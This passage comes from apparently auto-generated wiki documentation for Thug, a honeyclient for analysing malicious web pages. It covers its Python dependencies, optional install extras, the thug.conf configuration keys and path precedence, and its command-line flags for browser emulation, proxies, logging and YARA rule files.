| `beautifulsoup4` | 4.14.3 | HTML parsing |
| `lxml` | 6.0.2 | XML/HTML parsing backend |
| `html5lib` | 1.1 | HTML5-compliant parsing |
| `requests` | 2.32.5 | HTTP client |
| `requests-futures` | 1.0.2 | Async HTTP prefetch |
| `pysocks` | 1.7.1 | SOCKS proxy support |
| `pymongo` | 4.16.0 | MongoDB logging backend |
| `yara-python` | 4.5.4 | YARA classification rules |
| `pylibemu` | 1.0 | Shellcode emulation (wraps libemu) |
| `python-magic` | 0.4.27 | File type detection |
| `ssdeep` | 3.4 | Fuzzy hashing for sample deduplication |
| `pefile` | 2024.8.26 | PE binary parsing |
| `pillow` | 12.1.0 | Image processing |
| `dhash` | 1.4 | Perceptual favicon hashing |
| `rarfile` | 4.2 | RAR archive handling |
| `cssutils` | 2.11.1 | CSS parsing |
| `networkx` | 3.4.2 (py3.10) / 3.6.1 (py>3.10) | Exploit graph data structure |
| `zope.interface` | 8.2 | Interface/ABC mechanism for `IThugAPI` |
| `appdirs` | 1.4.4 | Platform-specific config path resolution |
| `charset-normalizer` | 3.4.4 | Encoding detection |
| `promise` | 2.3 | Promise-based async patterns |

Sources: [pyproject.toml:39-64]()

---

## Optional Dependency Groups

Four optional extras are defined in [pyproject.toml:72-88](). Each is installed using `pip install 'thug[<group>]'`.

**Dependency group overview:**

```mermaid
graph TD
    subgraph Core["pip install thug (core)"]
        CORE["stpyv8, beautifulsoup4, lxml,\nrequests, pymongo, yara-python,\npylibemu, ssdeep, pillow, ..."]
    end

    subgraph Extras["Optional extras"]
        ES["[elasticsearch]\nelasticsearch"]
        EG["[exploitgraph]\npygraphviz"]
        IMG["[image]\npytesseract\nweasyprint"]
        SC["[shellcode]\nspeakeasy-emulator"]
    end

    CORE --> ES
    CORE --> EG
    CORE --> IMG
    CORE --> SC
```

Sources: [pyproject.toml:72-88]()

### `elasticsearch`

```sh
pip install 'thug[elasticsearch]'
```

Installs the `elasticsearch` Python client. Required for the ElasticSearch logging backend. Described further in [ElasticSearch Logging](#7.2) and [Configuration](#2.2).

Sources: [pyproject.toml:73-75]()

### `exploitgraph`

```sh
pip install 'thug[exploitgraph]'
```

Installs `pygraphviz`, which wraps the `graphviz` system library. Required for generating exploit network graph visualizations. The `ExploitGraph` class in [thug/Logging/modules/ExploitGraph.py]() uses `networkx` for graph data and relies on `pygraphviz` for rendering.

> **Note:** On macOS, `pygraphviz` requires explicit include/library paths pointing to the Homebrew graphviz prefix:
> ```sh
> pip install --config-settings="--global-option=build_ext" \
>   --config-settings="--global-option=-I$(brew --prefix graphviz)/include/" \
>   --config-settings="--global-option=-L$(brew --prefix graphviz)/lib/" \
>   pygraphviz
> ```

Sources: [pyproject.toml:77-79](), [.github/workflows/osx.yml:31]()

### `image`

```sh
pip install 'thug[image]'
```

Installs:
- `weasyprint` — renders HTML to PDF for screenshot capture
- `pytesseract` — wraps the `tesseract-ocr` system binary for OCR on captured images

Requires `tesseract-ocr` to be installed at the OS level. See [Screenshot and Image Processing](#8.3).

Sources: [pyproject.toml:81-84]()

### `shellcode`

```sh
pip install 'thug[shellcode]'
```

Installs `speakeasy-emulator`, an alternative shellcode emulation backend. The core `pylibemu` (wrapping `libemu`) is always installed; `speakeasy-emulator` provides a second engine. See [Shellcode Analysis](#8.1).

Sources: [pyproject.toml:86-88]()

---

## Dependency-to-Subsystem Map

This diagram maps each major dependency to the Thug subsystem that consumes it.

```mermaid
graph LR
    subgraph JSExecution["JS Execution"]
        stpyv8["stpyv8"]
    end

    subgraph Parsing["HTML/CSS Parsing"]
        bs4["beautifulsoup4"]
        lxml_dep["lxml"]
        html5lib_dep["html5lib"]
        cssutils_dep["cssutils"]
    end

    subgraph Networking["Networking"]
        requests_dep["requests"]
        requestsfutures["requests-futures"]
        pysocks_dep["pysocks"]
    end

    subgraph Classification["Classification (YARA)"]
        yarapython["yara-python"]
    end

    subgraph ShellcodeEmu["Shellcode Emulation"]
        pylibemu_dep["pylibemu"]
        speakeasy["speakeasy-emulator"]
    end

    subgraph Logging["Logging"]
        pymongo_dep["pymongo"]
        elasticsearch_dep["elasticsearch"]
    end

    subgraph ImageProc["Image / Screenshot"]
        pillow_dep["pillow"]
        weasyprint_dep["weasyprint"]
        pytesseract_dep["pytesseract"]
        dhash_dep["dhash"]
    end

    subgraph GraphViz["Exploit Graph"]
        pygraphviz_dep["pygraphviz"]
        networkx_dep["networkx"]
    end

    subgraph FileHandling["File Handling"]
        rarfile_dep["rarfile"]
        pefile_dep["pefile"]
        pythonmagic["python-magic"]
        ssdeep_dep["ssdeep"]
    end

    stpyv8 --> JSEngine["JSEngine\nthug/DOM/JSEngine.py"]
    bs4 --> DFT["DFT\nthug/DOM/DFT.py"]
    lxml_dep --> DFT
    html5lib_dep --> DFT
    cssutils_dep --> DFT
    requests_dep --> HTTPSession["HTTPSession\nthug/DOM/HTTPSession.py"]
    requestsfutures --> HTTPSession
    pysocks_dep --> HTTPSession
    yarapython --> BaseClassifier["BaseClassifier\nthug/Classifier/"]
    pylibemu_dep --> Shellcode["Shellcode\nthug/Analysis/shellcode/"]
    speakeasy --> Shellcode
    pymongo_dep --> MongoDB["MongoDB\nthug/Logging/modules/MongoDB.py"]
    elasticsearch_dep --> ES["ElasticSearch\nthug/Logging/modules/ElasticSearch.py"]
    pillow_dep --> MIMEHandler["MIMEHandler\nthug/DOM/MIMEHandler.py"]
    weasyprint_dep --> Screenshot["Screenshot\nthug/Analysis/screenshot/"]
    pytesseract_dep --> Screenshot
    dhash_dep --> Favicon["Favicon\nthug/Analysis/favicon/"]
    pygraphviz_dep --> ExploitGraph["ExploitGraph\nthug/Logging/modules/ExploitGraph.py"]
    networkx_dep --> ExploitGraph
    rarfile_dep --> MIMEHandler
    pefile_dep --> Shellcode
    pythonmagic --> MIMEHandler
    ssdeep_dep --> SampleLogging["SampleLogging\nthug/Logging/"]
```

Sources: [pyproject.toml:39-88](), [.github/workflows/linux.yml:26-38](), [.github/workflows/osx.yml:26-40]()

---

## Post-Installation: Configuration Files

After installation, Thug looks for its configuration file (`thug.conf`) in a precedence-ordered set of paths. The CI workflows install the bundled default configuration to `/etc/thug/`:

```sh
sudo mkdir -p /etc/thug/
sudo cp -R thug/conf/* /etc/thug/
```

The bundled defaults are located in [thug/conf/thug.conf](). Full details on the configuration system are covered in [Configuration](#2.2).

Sources: [.github/workflows/linux.yml:46-49](), [.github/workflows/osx.yml:43-45](), [thug/conf/thug.conf:1-26]()

---

## Installing All Extras (for Testing)

The `test` extra group, used by tox and CI, installs all testable extras together:

```sh
pip install 'thug[elasticsearch,exploitgraph,image]'
```

Note that `shellcode` (speakeasy) is not included in the `test` group [pyproject.toml:96]().

The tox configuration in [tox.ini:31-32]() runs `pip install .` followed by `pip install .[test]` in each environment.

Sources: [pyproject.toml:95-105](), [tox.ini:29-32]()

---

# Page: Configuration

# Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [.gitignore](.gitignore)
- [.readthedocs.yaml](.readthedocs.yaml)
- [README.rst](README.rst)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/conf.py](docs/source/conf.py)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/requirements.txt](docs/source/requirements.txt)
- [docs/source/usage.rst](docs/source/usage.rst)
- [tests/Logging/__init__.py](tests/Logging/__init__.py)
- [tests/__init__.py](tests/__init__.py)
- [tests/test_files/thug.conf](tests/test_files/thug.conf)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/__init__.py](thug/__init__.py)
- [thug/conf/thug.conf](thug/conf/thug.conf)
- [tools/README.md](tools/README.md)

</details>



This page covers the `thug.conf` file: its location, the precedence rules that determine which copy Thug reads, and a reference for every configuration key it supports. Runtime options such as user-agent selection, proxy settings, and logging flags are set on the command line rather than in this file; see [Command-Line Usage](#2.3) for those. For the programmatic API equivalents, see [ThugAPI Class Reference](#3.1).

---

## Configuration Path Precedence

Thug does not require a hand-crafted configuration file. A working default ships inside the package at `thug/conf/thug.conf`. Custom files are only needed when you want to change those defaults.

The resolution order is defined in [thug/__init__.py:10-19]():

**Resolution diagram — `__configuration_path__` selection**

```mermaid
flowchart TD
    A["Start: __configuration_path__ =\n__package_configuration_path__\n(thug/conf inside installed package)"]
    B{"Does\n__user_configuration_path__\nexist?"}
    C["__configuration_path__ =\n__user_configuration_path__"]
    D{"Does\n__global_configuration_path__\nexist?"}
    E["__configuration_path__ =\n__global_configuration_path__\n(/etc/thug)"]
    F["Use resolved __configuration_path__"]

    A --> B
    B -->|"Yes"| C
    B -->|"No"| D
    C --> D
    D -->|"Yes"| E
    D -->|"No"| F
    E --> F
```

Sources: [thug/__init__.py:10-19]()

The three candidate roots, in order of increasing priority:

| Priority | Variable | Typical path |
|---|---|---|
| Lowest | `__package_configuration_path__` | `<site-packages>/thug/conf` |
| Middle | `__user_configuration_path__` | Linux: `~/.config/thug`; macOS: `~/Library/Application Support/thug` |
| Highest | `__global_configuration_path__` | `/etc/thug` |

The global path (`/etc/thug`) always wins if it exists. The user-specific path is computed using the `appdirs` library, so exact paths follow the platform convention. Neither user nor global directories are created automatically — Thug creates them only if you copy the defaults there yourself.

Reinstalling or upgrading Thug does **not** overwrite an existing user or global configuration directory.

Sources: [thug/__init__.py:1-26](), [docs/source/configuration.rst:1-39]()

---

## Sub-paths Derived from the Configuration Root

Once `__configuration_path__` is resolved, all other runtime paths are derived from it:

**Configuration directory layout**

```mermaid
graph TD
    ROOT["__configuration_path__\n(e.g. /etc/thug or thug/conf)"]

    ROOT --> PERS["__personalities_path__\nconf/personalities"]
    ROOT --> RULES["__rules_path__\nconf/rules"]
    ROOT --> SCRIPTS["__scripts_path__\nconf/scripts"]
    ROOT --> PLUGINS["__plugins_path__\nconf/plugins"]
    ROOT --> HOOKS["__hooks_path__\nconf/hooks"]

    RULES --> HC["htmlclassifier/"]
    RULES --> JC["jsclassifier/"]
    RULES --> VC["vbsclassifier/"]
    RULES --> UC["urlclassifier/"]
    RULES --> SC["sampleclassifier/"]
    RULES --> TC["textclassifier/"]
    RULES --> CC["cookieclassifier/"]
    RULES --> IC["imageclassifier/"]
    RULES --> HF["htmlfilter/"]
    RULES --> JF["jsfilter/"]
    RULES --> VF["vbsfilter/"]
    RULES --> UF["urlfilter/"]
    RULES --> SF["samplefilter/"]
    RULES --> TF["textfilter/"]
    RULES --> CF["cookiefilter/"]
    RULES --> IF_["imagefilter/"]
```

Sources: [thug/__init__.py:21-43]()

The module-level constants exported by `thug/__init__.py` are used throughout the codebase to locate YARA rule files, browser personality JSON files, JavaScript hook files, and plugin directories. Overriding any of these directories therefore requires only placing a correctly structured directory tree in your chosen configuration root.

---

## The `thug.conf` File

The file is an INI-style file parsed by Python's `configparser`. The package default is at [thug/conf/thug.conf:1-28]().

```ini
[jsengine]
engine:    v8

# Logging modules

[json]
enable:    true

[mongodb]
enable:    false
host:      mongodb://localhost:27018

[elasticsearch]
enable:    false
url:       http://192.168.56.101:9200
index:     thug

# Analysis modules

[honeyagent]
enable:    false
scanurl:

[awis]
enable:    false
apikey:
secretkey:
```

Sources: [thug/conf/thug.conf:1-28]()

---

## Configuration Sections Reference

### `[jsengine]`

Controls which JavaScript engine Thug uses.

| Key | Default | Description |
|---|---|---|
| `engine` | `v8` | JavaScript engine identifier. Only `v8` (via STPyV8) is currently supported. |

The engine selection is detected at import time in [thug/__init__.py:45-51](). If `STPyV8` cannot be imported, `__jsengine__` remains an empty string and JavaScript execution is unavailable.

---

### `[json]`

Controls the JSON logging module.

| Key | Default | Description |
|---|---|---|
| `enable` | `true` | When `true`, Thug writes a full-session JSON report. |

When file logging is also active, the JSON report is written to a `.json` file in the log directory. If MongoDB logging is enabled, the report is also stored in the `json` collection. See [JSON Logging](#7.3) for the report schema.

---

### `[mongodb]`

Controls the MongoDB logging backend.

| Key | Default | Description |
|---|---|---|
| `enable` | `false` | Set to `true` to write analysis results to MongoDB. |
| `host` | `mongodb://localhost:27018` | MongoDB connection URI. Can also be overridden at runtime with `--mongodb-address`. |

If MongoDB is enabled but unavailable, Thug emits a warning and continues without aborting. All collection schemas are documented in [MongoDB Logging](#7.1).

The test environment uses a slightly different host value; see [tests/test_files/thug.conf:1-8]() for the test configuration.

---

### `[elasticsearch]`

Controls the ElasticSearch logging backend.

| Key | Default | Description |
|---|---|---|
| `enable` | `false` | Set to `true` to enable ElasticSearch logging. |
| `url` | `http://192.168.56.101:9200` | HTTP URL of the ElasticSearch node. |
| `index` | `thug` | Index name where documents are stored. |

ElasticSearch logging must also be enabled at runtime with the `-G` / `--elasticsearch-logging` flag. The configuration file controls connection parameters; the command-line flag gates activation. See [ElasticSearch Logging](#7.2).

---

### `[honeyagent]`

Controls the HoneyAgent Java sandbox integration.

| Key | Default | Description |
|---|---|---|
| `enable` | `false` | Set to `true` to submit Java applets to a HoneyAgent daemon. |
| `scanurl` | _(empty)_ | HTTP URL of the HoneyAgent daemon endpoint (e.g., `http://192.168.56.101:8000`). |

HoneyAgent support can also be disabled at runtime with `-k` / `--no-honeyagent` regardless of this file. If `scanurl` is empty and `enable` is `true`, no submissions are attempted. See [HoneyAgent Integration](#8.2) for details.

---

### `[awis]`

Controls the Alexa Web Information Service (AWIS) integration.

| Key | Default | Description |
|---|---|---|
| `enable` | `false` | Set to `true` to query AWIS for domain intelligence on each visited domain. |
| `apikey` | _(empty)_ | AWIS API key. |
| `secretkey` | _(empty)_ | AWIS secret key. |

AWIS must also be enabled at runtime with `-E` / `--awis`. Queries are only made when both the configuration and the flag are active. See [Web Intelligence Modules](#8.4).

---

## Module-to-Config Relationship

The diagram below maps which Thug code modules consume which configuration sections.

```mermaid
graph LR
    CONF["thug.conf"]

    CONF --> JSE["[jsengine]\n→ thug/DOM/JSEngine.py"]
    CONF --> JSON["[json]\n→ thug/Logging/modules/JSON.py"]
    CONF --> MONGO["[mongodb]\n→ thug/Logging/modules/MongoDB.py"]
    CONF --> ES["[elasticsearch]\n→ thug/Logging/modules/ElasticSearch.py"]
    CONF --> HA["[honeyagent]\n→ thug/Analysis/HoneyAgent/HoneyAgent.py"]
    CONF --> AWIS["[awis]\n→ thug/Analysis/awis/"]
```

Sources: [thug/conf/thug.conf:1-28](), [thug/__init__.py:1-51]()

---

## Creating a Custom Configuration

To override defaults without modifying the installed package:

1. **User-level** (affects only your account):
   ```
   # Linux
   mkdir -p ~/.config/thug
   cp -r <site-packages>/thug/conf/* ~/.config/thug/

   # macOS
   mkdir -p ~/Library/Application\ Support/thug
   cp -r <site-packages>/thug/conf/* ~/Library/Application\ Support/thug/
   ```

2. **System-level** (affects all users):
   ```
   sudo mkdir -p /etc/thug
   sudo cp -r <site-packages>/thug/conf/* /etc/thug/
   ```

After copying, edit `thug.conf` in the new directory. The directory structure (personalities, rules, scripts, plugins, hooks sub-directories) must also be present for those features to work, which is why a full recursive copy is recommended.

Thug never modifies the user or global configuration directories during an upgrade, so your customizations will persist across package updates.

Sources: [docs/source/configuration.rst:14-39](), [thug/__init__.py:15-25]()

---

# Page: Command-Line Usage

# Command-Line Usage

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/api.rst](docs/source/api.rst)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [tests/ThugAPI/test_ThugAPI.py](tests/ThugAPI/test_ThugAPI.py)
- [tests/ThugAPI/test_abstractmethod.py](tests/ThugAPI/test_abstractmethod.py)
- [tests/functional/test_classifiers.py](tests/functional/test_classifiers.py)
- [tests/functional/test_misc_chrome.py](tests/functional/test_misc_chrome.py)
- [tests/functional/test_misc_firefox.py](tests/functional/test_misc_firefox.py)
- [tests/functional/test_misc_ie100.py](tests/functional/test_misc_ie100.py)
- [tests/functional/test_misc_ie110.py](tests/functional/test_misc_ie110.py)
- [tests/functional/test_misc_ie60.py](tests/functional/test_misc_ie60.py)
- [tests/functional/test_misc_ie70.py](tests/functional/test_misc_ie70.py)
- [tests/functional/test_misc_ie90.py](tests/functional/test_misc_ie90.py)
- [tests/functional/test_misc_safari.py](tests/functional/test_misc_safari.py)
- [tests/functional/test_webtracking.py](tests/functional/test_webtracking.py)
- [tests/samples/misc/testHTMLAudioElement.html](tests/samples/misc/testHTMLAudioElement.html)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/ThugAPI/IThugAPI.py](thug/ThugAPI/IThugAPI.py)
- [thug/ThugAPI/ThugAPI.py](thug/ThugAPI/ThugAPI.py)
- [thug/ThugAPI/ThugOpts.py](thug/ThugAPI/ThugOpts.py)
- [thug/ThugAPI/abstractmethod.py](thug/ThugAPI/abstractmethod.py)
- [thug/thug.py](thug/thug.py)

</details>



This page documents every flag accepted by the `thug` command-line tool: browser personality selection, proxy and network settings, DOM event handling, logging modes, YARA classifier and filter rule files, plugin version overrides, and analysis mode controls.

For the programmatic Python interface that the CLI is built on top of, see [3]. For configuration file settings that affect default values, see [2.2].

---

## Synopsis

```
thug [options] url
```

The `url` argument is positional and optional; it is omitted only when using `--version` or `--list-ua`.

---

## How Arguments Are Dispatched

The `Thug` class in [thug/thug.py:33-109]() subclasses `ThugAPI`. The `parse_args()` function at [thug/thug.py:112-530]() builds an `argparse.Namespace` where each argument's `dest` is deliberately set to the name of the corresponding `ThugAPI` method. `Thug.analyze()` at [thug/thug.py:69-109]() iterates over the namespace and calls `do_parse_arg()` for each entry, which resolves and calls the matching method on `self` via `getattr`.

**Diagram: CLI argument dispatch to ThugAPI and ThugOpts**

```mermaid
flowchart TD
    CLI["thug CLI\nthug/thug.py"] --> PA["parse_args()\nreturns argparse.Namespace"]
    PA --> TI["Thug.__init__(args)\nThug class"]
    TI --> TA["Thug.analyze()"]
    TA --> DPA["do_parse_arg(arg_name, arg_value)\nfor each namespace entry"]
    DPA --> SETTERS["ThugAPI setter methods\ne.g. set_useragent(), set_proxy()"]
    SETTERS --> OPTS["log.ThugOpts fields\nThugOpts instance"]
    TA --> LI["log_init(url)\nThugLogging.set_basedir()"]
    LI --> PRE["ThugPlugins(PRE_ANALYSIS_PLUGINS)"]
    PRE --> CHOICE{"args.local or\nargs.local_nofetch?"}
    CHOICE -->|"True"| RL["run_local(url)"]
    CHOICE -->|"False"| RR["run_remote(url)"]
    RL --> POST["ThugPlugins(POST_ANALYSIS_PLUGINS)"]
    RR --> POST
    POST --> LE["log_event()"]
```

Two argument names, `set_log_dir` and `set_log_quiet`, are deferred and applied only after `log_init()` because they require `ThugLogging` to already exist ([thug/thug.py:98-100]()).

Sources: [thug/thug.py:33-109](), [thug/thug.py:112-530](), [thug/ThugAPI/ThugAPI.py:50-109]()

---

## General Options

| Flag | Short | Description |
|------|-------|-------------|
| `--version` | `-V` | Print Thug version and JS engine version, then exit |
| `--list-ua` | `-i` | List all available user agent personality strings, then exit |
| `--help` | `-h` | Print usage summary |

Sources: [thug/thug.py:125-131]()

---

## Browser Personality

| Flag | Short | Default | Description |
|------|-------|---------|-------------|
| `--useragent <name>` | `-u` | `winxpie60` | Emulated browser personality |

The personality name corresponds to a JSON profile file under `thug/DOM/Personality/`. Use `--list-ua` (`-i`) to print all valid values. The selected personality controls the `User-Agent` header, `navigator.*` properties, `documentMode`, and platform-specific JS behavior.

**Diagram: useragent flag to Personality**

```mermaid
flowchart LR
    FLAG["-u / --useragent\ndest=set_useragent"] --> SETTER["ThugAPI.set_useragent()\nThugAPI.py:148-149"]
    SETTER --> OPTS["log.ThugOpts.useragent\nThugOpts._useragent"]
    OPTS --> PERS["ThugOpts.Personality\nPersonality JSON profiles"]
    PERS --> WIN["Window(personality=useragent)\nDOM.Window.py"]
```

A selection of personality keys visible in the test suite:

| Key | Browser / OS |
|-----|-------------|
| `winxpie60` | Internet Explorer 6.0 on Windows XP |
| `winxpie70` | Internet Explorer 7.0 on Windows XP |
| `win7ie90` | Internet Explorer 9.0 on Windows 7 |
| `win7ie100` | Internet Explorer 10.0 on Windows 7 |
| `win10ie110` | Internet Explorer 11.0 on Windows 10 |
| `win7chrome49` | Chrome 49 on Windows 7 |
| `winxpchrome20` | Chrome 20 on Windows XP |
| `linuxfirefox40` | Firefox 40 on Linux |
| `win7firefox3` | Firefox 3 on Windows 7 |
| `osx10safari5` | Safari 5 on OS X 10 |
| `osx11safari14` | Safari 14 on OS X 11 |
| `ipadsafari9` | Safari 9 on iPad |

Sources: [thug/thug.py:133-138](), [thug/ThugAPI/ThugAPI.py:148-149](), [thug/ThugAPI/ThugOpts.py:52]()

---

## DOM Events and Timing

| Flag | Short | Default | Description |
|------|-------|---------|-------------|
| `--events <list>` | `-e` | _(none)_ | Comma-separated DOM events to fire beyond the defaults |
| `--delay <ms>` | `-w` | `0` (no cap) | Cap `setTimeout`/`setInterval` delay to this value in milliseconds |

The `load` and `mousemove` events are always dispatched by default and do not need to be listed. Events commonly used in tests: `click`, `storage`.

Sources: [thug/thug.py:140-152](), [thug/ThugAPI/ThugOpts.py:54-55]()

---

## Network Options

| Flag | Short | Default | Description |
|------|-------|---------|-------------|
| `--proxy <url>` | `-p` | _(none)_ | Proxy URL |
| `--referer <url>` | `-r` | `about:blank` | HTTP `Referer` header value |
| `--connect-timeout <s>` | `-O` | `10` | TCP connection timeout in seconds |
| `--proxy-connect-timeout <s>` | `-B` | `5` | Proxy connection timeout in seconds |
| `--timeout <s>` | `-T` | `600` | Overall analysis watchdog timeout in seconds |
| `--broken-url` | `-c` | off | Enable broken URL mode |
| `--async-prefetch` | `-b` | off | Enable asynchronous resource prefetching |
| `--no-down-prevent` | `-s` | off | Disable the download prevention mechanism |

### Proxy Format

```
scheme://[username:password@]host:port
```

Supported schemes (validated in `ThugOpts.set_proxy()` at [thug/ThugAPI/ThugOpts.py:93-110]()):

| Scheme | Description |
|--------|-------------|
| `http` | HTTP proxy |
| `socks4` | SOCKS4 proxy |
| `socks5` | SOCKS5 proxy |
| `socks5h` | SOCKS5 with remote DNS resolution |

An invalid scheme causes `ThugOpts.set_proxy()` to print an error and call `sys.exit(0)`.

Sources: [thug/thug.py:162-365](), [thug/ThugAPI/ThugOpts.py:30-110]()

---

## Analysis Input Mode

| Flag | Short | Description |
|------|-------|-------------|
| `--local` | `-l` | Treat `url` as a local filesystem path; calls `run_local()` |
| `--local-nofetch` | `-x` | Local file analysis with remote content fetching disabled |
| _(neither)_ | | Treat `url` as a remote URL; calls `run_remote()` |

**Diagram: input mode selection**

```mermaid
flowchart TD
    A["Thug.analyze()\nthug/thug.py:69"] --> B{"args.local or\nargs.local_nofetch?"}
    B -->|"True"| C["run_local(url)\nThugAPI.run_local()"]
    B -->|"False"| D["run_remote(url)\nThugAPI.run_remote()"]
    C --> E["opens local file\nparses with w3c.parseString()\nWindow on about:blank"]
    D --> F["window.open(url)\nHTTP fetch via HTTPSession"]
```

The selection logic is at [thug/thug.py:76-79](). Both `local` and `local_nofetch` are excluded from the `do_parse_arg` loop and handled explicitly.

Sources: [thug/thug.py:235-244](), [thug/thug.py:76-79](), [thug/ThugAPI/ThugAPI.py:473-562]()

---

## Logging Options

### Output destination

| Flag | Short | Default | Description |
|------|-------|---------|-------------|
| `--logdir <path>` | `-n` | _(auto from URL)_ | Override the log output directory |
| `--output <file>` | `-o` | _(none)_ | Append log output to this file via `logging.FileHandler` |
| `--quiet` | `-q` | off | Suppress console output (adds `OpaqueFilter` to stream handlers) |

### Verbosity

| Flag | Short | Effect |
|------|-------|--------|
| `--verbose` | `-v` | Sets log level to `logging.INFO` |
| `--debug` | `-d` | Sets log level to `logging.DEBUG` |
| `--http-debug` | `-g` | Increments `ThugOpts.http_debug` by 1; can be repeated |

### Storage backends

| Flag | Default | Description |
|------|---------|-------------|
| `--file-logging` | off | Write analysis artifacts to flat files on disk |
| `--json-logging` | off | Write a full-session JSON report |
| `--elasticsearch-logging` | off | Index results into ElasticSearch |
| `--mongodb-address <addr>` | _(from `thug.conf`)_ | Override MongoDB connection address at runtime |

### Content logging

| Flag | Default | Description |
|------|---------|-------------|
| `--features-logging` | off | Record HTML character/whitespace feature statistics |
| `--ssl-verify` | off | Enable SSL certificate chain verification |
| `--no-code-logging` | code logging on | Disable logging of intercepted script code snippets |
| `--no-cert-logging` | cert logging on | Disable SSL certificate logging |

Note: `--code-logging` and `--cert-logging` are enabled by default in `ThugOpts` (`_code_logging = True`, `_cert_logging = True` at [thug/ThugAPI/ThugOpts.py:60-61]()). The CLI flags disable them.

Sources: [thug/thug.py:154-161](), [thug/thug.py:245-266](), [thug/ThugAPI/ThugAPI.py:178-344](), [thug/ThugAPI/ThugOpts.py:56-74]()

---

## Analysis Mode Flags

| Flag | Short | Default | Description |
|------|-------|---------|-------------|
| `--extensive` | `-j` | off | Follow and fetch all linked pages |
| `--threshold <n>` | `-t` | `0` (unlimited) | Maximum number of pages to fetch |
| `--attachment` | `-m` | off | Enable attachment mode |

`threshold = 0` means no limit. The value is stored in `ThugOpts.threshold` and checked during URL fetching.

Sources: [thug/thug.py:171-177](), [thug/thug.py:334-344](), [thug/ThugAPI/ThugOpts.py:45-47]()

---

## Analysis Module Flags

| Flag | Short | Default | Description |
|------|-------|---------|-------------|
| `--no-honeyagent` | `-k` | HoneyAgent enabled | Disable HoneyAgent Java sandbox integration |
| `--image-processing` | `-a` | off | Enable image OCR and classification via pytesseract |
| `--screenshot` | `-f` | off | Capture a PDF screenshot via weasyprint |
| `--awis` | `-E` | off | Enable Alexa Web Information Service domain lookups |
| `--web-tracking` | `-z` | off | Enable web tracking inspection (cookies, localStorage, sessionStorage) |

`ThugOpts._honeyagent` defaults to `True` ([thug/ThugAPI/ThugOpts.py:71]()); `--no-honeyagent` calls `disable_honeyagent()` which sets it to `False`.

Sources: [thug/thug.py:195-225](), [thug/ThugAPI/ThugAPI.py:331-356]()

---

## Plugin Version Overrides

These flags control which plugin versions are reported to the analyzed page via `ThugVulnModules`. The `--no-*` variants disable the plugin entirely so it appears absent to JavaScript.

| Flag | Short | Default | Paired disable flag |
|------|-------|---------|---------------------|
| `--adobepdf <version>` | `-A` | `9.1.0` | `--no-adobepdf` (`-P`) |
| `--shockwave <version>` | `-S` | `10.0.64.0` | `--no-shockwave` (`-R`) |
| `--javaplugin <version>` | `-J` | `1.6.0.32` | `--no-javaplugin` (`-K`) |
| `--silverlight <version>` | `-L` | `4.0.50826.0` | `--no-silverlight` (`-N`) |

These map to `ThugAPI` setters that delegate to `ThugVulnModules` at [thug/ThugAPI/ThugAPI.py:247-269]().

Sources: [thug/thug.py:274-332](), [thug/ThugAPI/ThugAPI.py:247-269]()

---

## YARA Classifier Rule Files

Each content type has its own classifier. These flags accept a comma-separated list of YARA `.yar` file paths. The `rules_list()` helper at [thug/thug.py:113-114]() expands each path to absolute form before passing it to `add_rule()`.

| Flag | `ThugAPI` method | Classifier |
|------|-----------------|------------|
| `--htmlclassifier <files>` | `add_htmlclassifier()` | `log.HTMLClassifier` |
| `--urlclassifier <files>` | `add_urlclassifier()` | `log.URLClassifier` |
| `--jsclassifier <files>` | `add_jsclassifier()` | `log.JSClassifier` |
| `--vbsclassifier <files>` | `add_vbsclassifier()` | `log.VBSClassifier` |
| `--sampleclassifier <files>` | `add_sampleclassifier()` | `log.SampleClassifier` |
| `--textclassifier <files>` | `add_textclassifier()` | `log.TextClassifier` |
| `--cookieclassifier <files>` | `add_cookieclassifier()` | `log.CookieClassifier` |
| `--imageclassifier <files>` | `add_imageclassifier()` | `log.ImageClassifier` |

Sources: [thug/thug.py:375-429](), [thug/ThugAPI/ThugAPI.py:387-409]()

---

## YARA Filter Rule Files

Filters suppress classification matches. Same comma-separated format as classifiers; resolved to absolute paths by `rules_list()`.

| Flag | `ThugAPI` method |
|------|-----------------|
| `--htmlfilter <files>` | `add_htmlfilter()` |
| `--urlfilter <files>` | `add_urlfilter()` |
| `--jsfilter <files>` | `add_jsfilter()` |
| `--vbsfilter <files>` | `add_vbsfilter()` |
| `--samplefilter <files>` | `add_samplefilter()` |
| `--textfilter <files>` | `add_textfilter()` |
| `--cookiefilter <files>` | `add_cookiefilter()` |
| `--imagefilter <files>` | `add_imagefilter()` |

For details on how classifiers and filters work, see [6].

Sources: [thug/thug.py:431-475](), [thug/ThugAPI/ThugAPI.py:411-433]()

---

## Execution Flow Summary

**Diagram: full execution sequence in `Thug.analyze()`**

```mermaid
sequenceDiagram
    participant CLI as "thug CLI\nthug/thug.py"
    participant PA as "parse_args()"
    participant TA as "Thug.analyze()"
    participant DPA as "do_parse_arg()"
    participant API as "ThugAPI setters"
    participant LI as "log_init()"
    participant PRE as "PRE_ANALYSIS_PLUGINS"
    participant RUN as "run_local / run_remote"
    participant POST as "POST_ANALYSIS_PLUGINS"
    participant LE as "log_event()"

    CLI->>PA: "parse CLI arguments"
    PA-->>CLI: "argparse.Namespace"
    CLI->>TA: "Thug(args)()"
